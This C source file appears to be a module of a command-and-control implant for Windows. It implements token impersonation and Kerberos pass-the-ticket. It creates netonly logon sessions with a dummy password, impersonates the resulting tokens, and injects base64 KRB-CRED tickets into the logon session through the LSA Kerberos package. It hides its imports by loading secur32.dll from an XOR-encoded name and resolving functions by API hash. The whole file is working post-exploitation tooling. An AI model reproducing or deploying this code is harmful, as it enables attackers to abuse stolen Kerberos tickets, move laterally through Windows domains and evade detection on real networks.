/*
 * token.c — module --token/--user/--ticket context on Windows.
 *
 * --user creates (or reuses) a netonly netlogon session with a dummy password,
 * --token selects one of those sessions, and --ticket imports a base64
 * KRB-CRED into that session before the module runs. The module worker
 * impersonates the selected token for its whole run and reverts afterwards.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "api.h"
#include "api_hash.h"
#include "ndll.h"

#include <windows.h>

#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#define C2_SESSION_MAX 16
#define C2_SESSION_NAME_MAX 256
#define C2_TICKET_MAX (64u * 1024u)
#define C2_LOGON32_LOGON_NEW_CREDENTIALS 9
#define C2_LOGON32_PROVIDER_WINNT50 3
#define C2_SECURITY_IMPERSONATION 2
#define C2_TOKEN_IMPERSONATION 2
#define C2_KERB_SUBMIT_TICKET_MESSAGE 21

typedef struct {
  char name[C2_SESSION_NAME_MAX];
  HANDLE token;
} c2_logon_session;

static c2_logon_session g_sessions[C2_SESSION_MAX];
static size_t g_session_count;

typedef struct {
  USHORT Length;
  USHORT MaximumLength;
  PCHAR Buffer;
} c2_lsa_string;

typedef struct {
  int32_t key_type;
  uint32_t length;
  uint32_t offset;
} c2_kerb_crypto_key32;

typedef struct {
  uint32_t message_type;
  LUID logon_id;
  uint32_t flags;
  c2_kerb_crypto_key32 key;
  uint32_t kerb_cred_size;
  uint32_t kerb_cred_offset;
} c2_kerb_submit_tkt_request;

_Static_assert(sizeof(c2_kerb_submit_tkt_request) == 36,
               "KERB_SUBMIT_TKT_REQUEST layout");

typedef LONG(NTAPI *c2_lsa_connect_fn)(PHANDLE);
typedef LONG(NTAPI *c2_lsa_deregister_fn)(HANDLE);
typedef LONG(NTAPI *c2_lsa_lookup_fn)(HANDLE, c2_lsa_string *, PULONG);
typedef LONG(NTAPI *c2_lsa_call_fn)(HANDLE, ULONG, PVOID, ULONG, PVOID *,
                                    PULONG, PULONG);
typedef LONG(NTAPI *c2_lsa_free_fn)(PVOID);

typedef struct {
  c2_lsa_connect_fn connect_untrusted;
  c2_lsa_deregister_fn deregister;
  c2_lsa_lookup_fn lookup;
  c2_lsa_call_fn call;
  c2_lsa_free_fn free;
} c2_lsa_api;

static c2_lsa_api g_lsa;

static int lsa_load(void) {
  if (g_lsa.connect_untrusted != NULL)
    return 0;
  static const uint8_t secur32_name[] = {0x29, 0x3f, 0x39, 0x2f, 0x28, 0x69,
                                         0x68, 0x74, 0x3e, 0x36, 0x36};
  void *base = c2_win_module_load_xor(C2_HASH_MOD_SECUR32, secur32_name,
                                      sizeof(secur32_name), 0x5a);
  if (base == NULL)
    return -1;
  g_lsa.connect_untrusted =
      (c2_lsa_connect_fn)c2_win_module_symbol_hash(base, 0x56d7a89cu, 0);
  g_lsa.deregister =
      (c2_lsa_deregister_fn)c2_win_module_symbol_hash(base, 0x6691d410u, 0);
  g_lsa.lookup =
      (c2_lsa_lookup_fn)c2_win_module_symbol_hash(base, 0x97da692au, 0);
  g_lsa.call = (c2_lsa_call_fn)c2_win_module_symbol_hash(base, 0x8dcae54cu, 0);
  g_lsa.free = (c2_lsa_free_fn)c2_win_module_symbol_hash(base, 0xca993040u, 0);
  if (g_lsa.connect_untrusted == NULL || g_lsa.deregister == NULL ||
      g_lsa.lookup == NULL || g_lsa.call == NULL || g_lsa.free == NULL) {
    memset(&g_lsa, 0, sizeof(g_lsa));
    return -1;
  }
  return 0;
}

static c2_logon_session *session_find(const char *name) {
  if (name == NULL)
    return NULL;
  for (size_t i = 0; i < g_session_count; i++)
    if (strcmp(g_sessions[i].name, name) == 0)
      return &g_sessions[i];
  return NULL;
}

/* Split DOMAIN/user or DOMAIN\\user; "." means local. */
static void split_user(const char *user, char *name, size_t name_cap,
                       char *domain, size_t domain_cap) {
  const char *sep = strchr(user, '/');
  if (sep == NULL)
    sep = strchr(user, '\\');
  if (sep == NULL) {
    snprintf(name, name_cap, "%s", user);
    snprintf(domain, domain_cap, ".");
    return;
  }
  size_t dl = (size_t)(sep - user);
  if (dl >= domain_cap)
    dl = domain_cap - 1;
  memcpy(domain, user, dl);
  domain[dl] = '\0';
  snprintf(name, name_cap, "%s", sep + 1);
}

static int session_make(const char *user, const char *key) {
  if (g_session_count >= C2_SESSION_MAX)
    return -1;
  char name[128], domain[128];
  split_user(user, name, sizeof(name), domain, sizeof(domain));
  HANDLE primary = NULL;
  if (!c2_wa.logon_user_a(name, domain, "DummyP4ss!",
                          C2_LOGON32_LOGON_NEW_CREDENTIALS,
                          C2_LOGON32_PROVIDER_WINNT50, &primary) ||
      primary == NULL)
    return -1;
  HANDLE impersonation = NULL;
  BOOL ok = c2_wa.duplicate_token_ex(primary, TOKEN_ALL_ACCESS, NULL,
                                     C2_SECURITY_IMPERSONATION,
                                     C2_TOKEN_IMPERSONATION, &impersonation);
  CloseHandle(primary);
  if (!ok || impersonation == NULL)
    return -1;
  c2_logon_session *s = &g_sessions[g_session_count++];
  snprintf(s->name, sizeof(s->name), "%s", key);
  s->token = impersonation;
  return 0;
}

static void set_err(char *err, int err_cap, const char *msg) {
  if (err != NULL && err_cap > 0)
    snprintf(err, (size_t)err_cap, "%s", msg);
}

static int import_ticket(const char *ticket_b64, char *err, int err_cap) {
  size_t b64_len = strlen(ticket_b64);
  size_t cap = b64_len / 4 * 3 + 4;
  if (cap == 0 || cap > C2_TICKET_MAX) {
    set_err(err, err_cap, "ticket too large");
    return -1;
  }
  uint8_t *kirbi = (uint8_t *)malloc(cap);
  if (kirbi == NULL) {
    set_err(err, err_cap, "out of memory");
    return -1;
  }
  size_t kirbi_len = 0;
  c2_status st =
      c2_base64url_decode(ticket_b64, b64_len, kirbi, cap, &kirbi_len);
  if (st != C2_OK || kirbi_len == 0 || lsa_load() != 0) {
    free(kirbi);
    set_err(err, err_cap, "ticket decode/LSA unavailable");
    return -1;
  }

  HANDLE lsa = NULL;
  LONG status = g_lsa.connect_untrusted(&lsa);
  if (status != 0 || lsa == NULL) {
    free(kirbi);
    if (err != NULL && err_cap > 0)
      snprintf(err, (size_t)err_cap, "LsaConnectUntrusted: 0x%08x",
               (unsigned)status);
    return -1;
  }
  char pkg_name[] = "kerberos";
  c2_lsa_string package = {(USHORT)strlen(pkg_name),
                           (USHORT)(strlen(pkg_name) + 1), pkg_name};
  ULONG package_id = 0;
  status = g_lsa.lookup(lsa, &package, &package_id);
  if (status != 0) {
    g_lsa.deregister(lsa);
    free(kirbi);
    if (err != NULL && err_cap > 0)
      snprintf(err, (size_t)err_cap, "LsaLookupAuthenticationPackage: 0x%08x",
               (unsigned)status);
    return -1;
  }

  size_t req_size = sizeof(c2_kerb_submit_tkt_request);
  size_t buf_len = req_size + kirbi_len;
  uint8_t *buf = (uint8_t *)calloc(1, buf_len);
  if (buf == NULL) {
    g_lsa.deregister(lsa);
    free(kirbi);
    set_err(err, err_cap, "out of memory");
    return -1;
  }
  c2_kerb_submit_tkt_request *req = (c2_kerb_submit_tkt_request *)buf;
  req->message_type = C2_KERB_SUBMIT_TICKET_MESSAGE;
  req->kerb_cred_size = (uint32_t)kirbi_len;
  req->kerb_cred_offset = (uint32_t)req_size;
  memcpy(buf + req_size, kirbi, kirbi_len);
  free(kirbi);

  PVOID response = NULL;
  ULONG response_len = 0;
  ULONG protocol_status = 0;
  status = g_lsa.call(lsa, package_id, buf, (ULONG)buf_len, &response,
                      &response_len, &protocol_status);
  if (response != NULL)
    g_lsa.free(response);
  free(buf);
  g_lsa.deregister(lsa);
  if (status != 0 || protocol_status != 0) {
    if (err != NULL && err_cap > 0)
      snprintf(err, (size_t)err_cap, "ticket rejected: 0x%08x/0x%08x",
               (unsigned)status, (unsigned)protocol_status);
    return -1;
  }
  return 0;
}

int c2_win_token_context_begin(const char *token, const char *user,
                               const char *ticket, char *err, int err_cap) {
  if (err != NULL && err_cap > 0)
    err[0] = '\0';
  int has_token = token != NULL && token[0] != '\0';
  int has_user = user != NULL && user[0] != '\0';
  int has_ticket = ticket != NULL && ticket[0] != '\0';
  if (!has_token && !has_user && !has_ticket)
    return 0;

  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0) {
    set_err(err, err_cap, "token support unavailable");
    return -1;
  }

  HANDLE htoken = NULL;
  c2_logon_session *session = NULL;
  if (has_token) {
    session = session_find(token);
    if (session == NULL) {
      set_err(err, err_cap, "token/session not found");
      return -1;
    }
    htoken = session->token;
    if (htoken == NULL) {
      set_err(err, err_cap, "token/session has no token");
      return -1;
    }
  } else if (has_user) {
    char key[C2_SESSION_NAME_MAX];
    char name[128], domain[128];
    split_user(user, name, sizeof(name), domain, sizeof(domain));
    if (strcmp(domain, ".") == 0)
      snprintf(key, sizeof(key), "%s", name);
    else
      snprintf(key, sizeof(key), "%s/%s", domain, name);
    session = session_find(key);
    if (session == NULL) {
      if (session_make(user, key) != 0) {
        set_err(err, err_cap, "creating netlogon session failed");
        return -1;
      }
      session = session_find(key);
    }
    if (session == NULL || session->token == NULL) {
      set_err(err, err_cap, "creating netlogon session failed");
      return -1;
    }
    htoken = session->token;
  }

  BOOL impersonating = FALSE;
  if (htoken != NULL) {
    if (!c2_wa.impersonate_logged_on_user(htoken)) {
      set_err(err, err_cap, "ImpersonateLoggedOnUser failed");
      return -1;
    }
    impersonating = TRUE;
  }
  if (has_ticket && import_ticket(ticket, err, err_cap) != 0) {
    if (impersonating)
      c2_wa.revert_to_self();
    return -1;
  }
  return 0;
}

void c2_win_token_context_end(void) {
  if (c2_wa.revert_to_self != NULL)
    (void)c2_wa.revert_to_self();
}
